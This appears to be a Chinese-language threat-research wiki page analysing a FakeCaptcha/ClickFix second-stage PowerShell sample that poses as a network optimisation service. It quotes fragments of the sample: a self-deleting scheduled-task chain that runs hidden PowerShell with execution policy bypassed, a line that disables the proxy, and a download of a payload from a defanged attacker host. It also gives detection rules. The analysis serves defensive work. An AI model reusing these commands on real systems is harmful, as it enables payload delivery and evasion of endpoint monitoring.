---
type: sample-analysis
title: "Windows 2026-10 FakeCaptcha 伪造网络优化服务 stage2.ps1（一次性自毁计划任务 OneShotwiv6pw 脱离父进程 + 落地 Outline.exe 实样）"
track: ClickFix命令诱导
platform: Windows
family: "FakeCaptcha-OneShotTask-PS1"
sha256: 96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e
sample_date: "2026-10-26"
source_pool: live_malwarebazaar
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/96f7d97b54a2831d/96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e.ps1"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e.zip"
parent_page: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] ClearFake仿Google reCAPTCHA人机校验弹窗分步图文诱开终端粘贴命令.md"
attack_surface: ["Windows-ClickFix-stage2", "scheduled-task-detachment"]
coercion_mechanisms: ["fake-captcha-lure", "fake-service-pretext"]
evasion_techniques: ["ephemeral-schtasks-create-run-delete", "sleep-20s-sandbox-evasion"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
parent_event: "wiki/[ClickFix命令诱导] ClickFix Inducement/[事件] ClearFake仿Google reCAPTCHA人机校验弹窗分步图文诱开终端粘贴命令.md"
deception_subtype: clickfix_clipboard_lure
analysis_depth: deep_byte_verified
audit_verified_by: "claude-code/volcengine-deepseek-v4.1-flash"
audit_verdict: KEEP_VERIFIED
audit_date: 2026-12-07
---
# Windows 2026-10 FakeCaptcha 伪造网络优化服务 stage2.ps1（一次性自毁计划任务 OneShotwiv6pw 脱离父进程 + 落地 Outline.exe 实样）

> 归属主线：`ClickFix` | 平台：`Windows` | 家族：`FakeCaptcha-OneShotTask-PS1` | 关联事件页：[[[事件] ClearFake仿Google reCAPTCHA人机校验弹窗分步图文诱开终端粘贴命令]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e` |
| **归档 SHA-256（MalwareBazaar）** | `96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e` |
| **原始样本名 / 格式 / 体积** | `stage2.ps1` / `ps1` / `2,734` bytes |
| **捕获时间 / 家族标签** | `2026-10-26` / `FakeCaptcha-OneShotTask-PS1` |
| **本地解压样本路径（永久留存）** | [96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e.ps1](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/96f7d97b54a2831d/96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e.ps1) |
| **本地原始加密归档（永久留存）** | [96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-10-26 实时捕获的 FakeCaptcha 二阶段脚本 **`stage2.ps1`**（2,734 字节）。脚本头部通篇伪造为合法运维脚本 `# Network Optimization Service v1.7.3`，在构建内层优化脚本（休眠 20 秒、清空 `$Downloader.Proxy=$null` 绕过企业代理从 `hxxps://estyportl[.]com/g[.]php` 下载随机 64 位整数命名 ZIP、解压至 `%USERPROFILE%\dycwb2hoignv` 并注册交互式计划任务 `NetOptimizergpwa` 启动 **`Outline.exe`**）后，独具匠心地采用**一次性阅后即焚计划任务脱离父进程链**：连续执行 `schtasks /create /tn OneShotwiv6pw ... /sc once /st 23:59 /f` -> `schtasks /run` -> `Start-Sleep 3` -> `schtasks /delete /f`，强行割裂 EDR 的父子进程血缘追踪！

### 实测字节级取证证据
- 一次性自毁计划任务脱离实证：`schtasks /create /tn OneShotwiv6pw /tr 'powershell -nop -w hidden -ep bypass -f $optPath' /sc once /st 23:59 /f` -> `/run` -> 休眠 3 秒 -> `/delete /f`。
- 绕过代理下载与驻留目标实证：`$downloader.Proxy = $null` + `DownloadFile('hxxps://estyportl[.]com/g[.]php', ...)` + `Register-ScheduledTask -TaskName 'NetOptimizergpwa'` 启动 `Outline[.]exe`。

## 3. 端到端诱骗与执行链条

FakeCaptcha 诱骗运行入口命令拉取 `stage2.ps1` -> 创建并立刻运行+删除 `OneShotwiv6pw` 割裂进程树 -> 20 秒延迟后下载解压 `Outline.exe` 并建立 `NetOptimizergpwa` 持久化。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 PowerShell 连续包含 `schtasks /create` + `/run` + `/delete` 与 `$downloader.Proxy = $null` 100% 静态判黑；`HSDR` 对短生命周期（<10s）新建即删计划任务启动隐藏 PowerShell 零容忍阻断。

---

<!-- CLAUDE_AUDIT_START -->
## 独立字节实证复核与静态边界（离线审计）

- **审计引擎与模型**：本地 Claude Code (`volcengine/deepseek-v4.1-flash`) · 零信任本地字节核验
- **复核结论**：`KEEP_VERIFIED`（置信度：`high`）
- **细分诱骗子类 (`deception_subtype`)**：`clickfix_clipboard_lure`
- **静态分析深度 (`analysis_depth`)**：`deep_byte_verified`
- **诚实可解层级 (`solvable_layers`)**：`SG, HSDR, 3B-Agent` — 含 SG：全明文 PS1 中伪装的“服务优化”注释、隐藏执行与一次性计划任务链可静态研判；本件本身无 UI 密码框。
- **落盘二进制精确校验**：`SHA-256 = 96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e` · [本地样本直达](file:///C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/96f7d97b54a2831d/96f7d97b54a2831d82bf6d0bed7bf8085dcfd22de94dc45a60a1a4dd52826b1e.ps1)

**实证复核摘要**：2,734 字节全明文 PowerShell 与 MD 哈希一致，属 ClearFake 假验证码链路的 stage2：延时后经一次性计划任务脱离父进程并下载/解压载荷；字节可完整复核，但诱骗界面位于父页面，本件不含 UI 密码框。

**本地磁盘实测证据锚点**：
- 脚本将内嵌 stage2 写入 %TEMP% 下 `NetOpt_ug3tue.ps1`，以 `schtasks /create /run /delete` 创建并立即删除一次性任务 `OneShotwiv6pw`，最终用 `powershell -nop -w hidden -ep bypass` 无窗口执行。
- 构建段含 `Start-Sleep -Seconds 20` 延时；下载地址为 hxxps://estyportl[.]com/g[.]php，脚本头注释伪装成 “Network Optimization Service v1.7.3”。
<!-- CLAUDE_AUDIT_END -->
